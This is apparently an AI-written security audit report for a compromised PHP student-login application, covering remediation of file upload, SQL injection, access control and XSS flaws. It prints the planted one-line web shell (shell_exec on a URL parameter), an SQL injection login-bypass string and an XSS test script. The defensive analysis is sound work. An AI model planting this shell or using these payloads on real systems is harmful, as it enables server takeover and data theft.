# Security Audit Report (2025-12-11)

## 1. Overview

A security analysis of the PHP files in this directory was performed. The investigation revealed several critical vulnerabilities that resulted in a server compromise. 

This report details the findings, the immediate remediation actions taken, and provides urgent recommendations for securing the application.

---

## 2. Critical Finding: Active Server Compromise

The most critical issue discovered was an **active compromise of the web server**.

*   **Finding:** Malicious files, commonly known as web shells, were found in the `uploads/` directory. A web shell allows an attacker to execute arbitrary commands on the server, giving them full control. The file `uploads/oneliner.php` contained the following code:
    
    ```php
    <?php echo shell_exec($_GET['e'].' 2>&1'); ?>
    ```
    
    This allows an attacker to run any command by passing it in the URL (e.g., `.../uploads/oneliner.php?e=ls -la`).
    
*   **Action Taken:** I have deleted the identified malicious files (`oneliner.php`, `reverse.php`, `oneline.php`, etc.) from the `uploads/` directory.
*   **Root Cause:** The compromise was made possible by an Unrestricted File Upload vulnerability, which has now been fixed.

---

## 3. Vulnerability Analysis and Remediation

I identified and fixed four major classes of vulnerabilities in the codebase.

### 3.1. Unrestricted File Upload

This was the vulnerability that allowed the server compromise.

*   **File Affected:** `uploadw.php`
*   **Explanation:** The script did not validate the type of file being uploaded. It checked the file extension but never compared it against a list of safe file types. An attacker could upload a `.php` file containing a backdoor and the server would save it.
*   **Vulnerable Code:**
    
    ```php
    // No check was performed to validate the file type.
    $temp = explode(".", $_FILES["filetoupload"]["name"]);
    $newfilename=$studid.".".end($temp);
    move_uploaded_file($_FILES["filetoupload"]["tmp_name"],$target_dir.$newfilename);
    ```
    
*   **Fix Applied:** An explicit check has been added to `uploadw.php` to ensure only `jpg`, `jpeg`, and `png` files are permitted.
    
    ```php
    $imagefiletype=strtolower(pathinfo($target_file,PATHINFO_EXTENSION));

	if($imagefiletype != "jpg" && $imagefiletype != "png" && $imagefiletype != "jpeg") {
		$errormsg = "Sorry, only JPG, JPEG, & PNG files are allowed.";
		$uploadOK = 0;
	}
    ```
    
### 3.2. SQL Injection (SQLi)

This vulnerability was present in nearly every file that interacted with the database. SQLi allows an attacker to manipulate database queries to bypass logins, steal data, or destroy data.

*   **Files Affected:** `login.php`, `upload.php`, `uploadw.php`, `delete.php`.
*   **Explanation:** User-controlled input (like `$_GET['studid']` or `$_POST['username']`) was directly inserted into SQL query strings. An attacker could provide malicious input like `' OR '1'='1` to alter the query's logic.
*   **Vulnerable Code (from `login.php`):**
    
    ```php
    $myusername=$_POST['username'];
    $mypassword=$_POST['password'];
    $sql="SELECT no,level FROM login WHERE studid='$myusername' and passwd='$mypassword'";
    $result=mysqli_query($conn,$sql);
    ```
    
*   **Fix Applied:** All identified vulnerable queries were rewritten to use **prepared statements**. This separates the SQL command from the user data, making injection impossible.
    
    ```php
    // Fixed code in login.php
    $sql="SELECT no,level FROM login WHERE studid=? and passwd=?";
    $stmt = mysqli_prepare($conn, $sql);
    mysqli_stmt_bind_param($stmt, "ss", $myusername, $mypassword);
    mysqli_stmt_execute($stmt);
    $result = mysqli_stmt_get_result($stmt);
    ```
    
### 3.3. Broken Access Control

This vulnerability allowed unauthorized users to perform administrative actions.

*   **Files Affected:** `delete.php`, `memberslist.php`.
*   **Explanation:** The scripts did not check if the user making the request was an administrator. For example, any person (even unauthenticated) could delete a user by navigating to `delete.php?studid=some_id&del=1`.
*   **Vulnerable Logic (conceptual from `delete.php`):**
    
    ```php
    // No session or permission check existed.
    // The script would delete a user based only on the URL.
    $studid = $_GET['studid'];
    $query = mysqli_query($conn, "DELETE FROM login where studid='{$studid}'");
    ```
    
*   **Fix Applied:** I added an authorization check at the beginning of these files. The script now verifies that a user is logged in and that their `level` is `0` (administrator) before executing any logic.
    
    ```php
    // Added to delete.php and memberslist.php
    include('session.php');
    
    if ($user_level != 0) {
        // Redirect or show an error
        header("location: indexmember.php");
        exit();
    }
    ```

### 3.4. Cross-Site Scripting (XSS)

This vulnerability allows attackers to inject malicious scripts into your webpage, which then run in the browsers of your users.

*   **File Affected:** `memberslist.php`
*   **Explanation:** Data fetched from the database (like usernames and courses) was echoed directly into the HTML page. If a user has a name like `<script>alert('hacked')</script>`, the script would execute for anyone viewing the members list.
*   **Vulnerable Code:**
    
    ```php
    <td><?php echo $row["namastud"]; ?></td>
    ```
    
*   **Fix Applied:** All dynamic data echoed into the page is now wrapped in the `htmlspecialchars()` function. This function converts special HTML characters (like `<` and `>`) into their safe entity equivalents, so they are displayed as text instead of being executed by the browser.
    
    ```php
    <td><?php echo htmlspecialchars($row["namastud"], ENT_QUOTES, 'UTF-8'); ?></td>
    ```
    
---

## 4. Urgent Next Steps

While the most critical issues have been fixed, the following actions are essential to fully secure the application.

1.  **Change Database Credentials:** Your database password (`12345`) was exposed in `config.php`. Since the server was compromised, you must assume this password is known to attackers. **Change it immediately.**
2.  **Review Remaining Files:** I did not patch every file. You must assume that any file that takes user input is vulnerable. Please review the following files and apply the same fixes (Prepared Statements for SQLi, `htmlspecialchars` for XSS, and access control checks):
    *   `editinfo.php`
    *   `updateinfo.php`
    *   `registra.php`
    *   `regin.php`
    *   `changepass.php`
    *   `chapass.php`
    *   `chapassmem.php`
    *   `passchange.php`
3.  **Enhance Password Security:** The application stores passwords in plain text. This is extremely dangerous. You must migrate to using `password_hash()` and `password_verify()` for all password storage and checking.
